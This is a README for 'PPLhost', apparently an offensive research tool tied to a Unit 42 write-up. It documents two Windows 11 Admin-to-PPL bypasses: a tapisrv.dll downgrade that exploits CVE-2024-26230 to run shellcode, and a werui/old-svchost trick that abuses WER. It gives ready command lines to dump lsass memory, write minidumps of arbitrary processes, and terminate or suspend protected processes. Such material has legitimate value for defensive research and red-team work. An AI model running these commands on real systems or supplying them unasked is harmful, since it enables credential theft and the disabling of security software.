# PPLhost

Link: [https://unit42.paloaltonetworks.com/bypassing-windows-ppl-pplhost/](https://unit42.paloaltonetworks.com/bypassing-windows-ppl-pplhost/)

Two driverless **Admin → PPL** primitives for Windows 11.

## Technique 1 — `tapisrv` downgrade + CVE-2024-26230 (`pplhost.exe`)

Installs the MS-signed catalog for a vulnerable (22621.1702) `tapisrv.dll`,
swaps the Telephony service's `ServiceDll` to it, raises the service to
**LocalSystem + SeDebug + PPL-WindowsLight**, then exploits CVE-2024-26230
over `ncalrpc:tapsrvlpc` to run shellcode *inside* the PPL host.

```cmd
pplhost.exe terminate  <process.exe>     :: TerminateProcess from PPL (case-sensitive)
pplhost.exe suspend    <process.exe>     :: NtSuspendProcess from PPL
pplhost.exe dump_lsass                   :: MiniDumpWriteDump -> System32\lsass.dmp

pplhost.exe --rerun ...                  :: skip one-time setup; use after
                                         :: the first full run on a boot
```

`<process.exe>` is case-sensitive.

## Technique 2 — `werui` + down-level `svchost` (`werui\poc_werui_oldsvchost.py`)

Registers a service whose `ImagePath` is a 22H2 `svchost.exe` (which still
honours `Parameters\ServiceMain` under PPL), points `ServiceDll` at the
in-box `werui.dll` and `ServiceMain` at `WerUIReportSilentProcessExit`,
then starts it as **PPL-WindowsLight** with argv that makes WER write a full
minidump of an arbitrary PID.

```cmd
python werui\poc_werui_oldsvchost.py --name lsass.exe --ppl
python werui\poc_werui_oldsvchost.py --pid <N>       --ppl
python werui\poc_werui_oldsvchost.py --cleanup
```

Dumps land in `C:\WerSpeDump\`.

Both tools must be run from an **elevated** prompt.
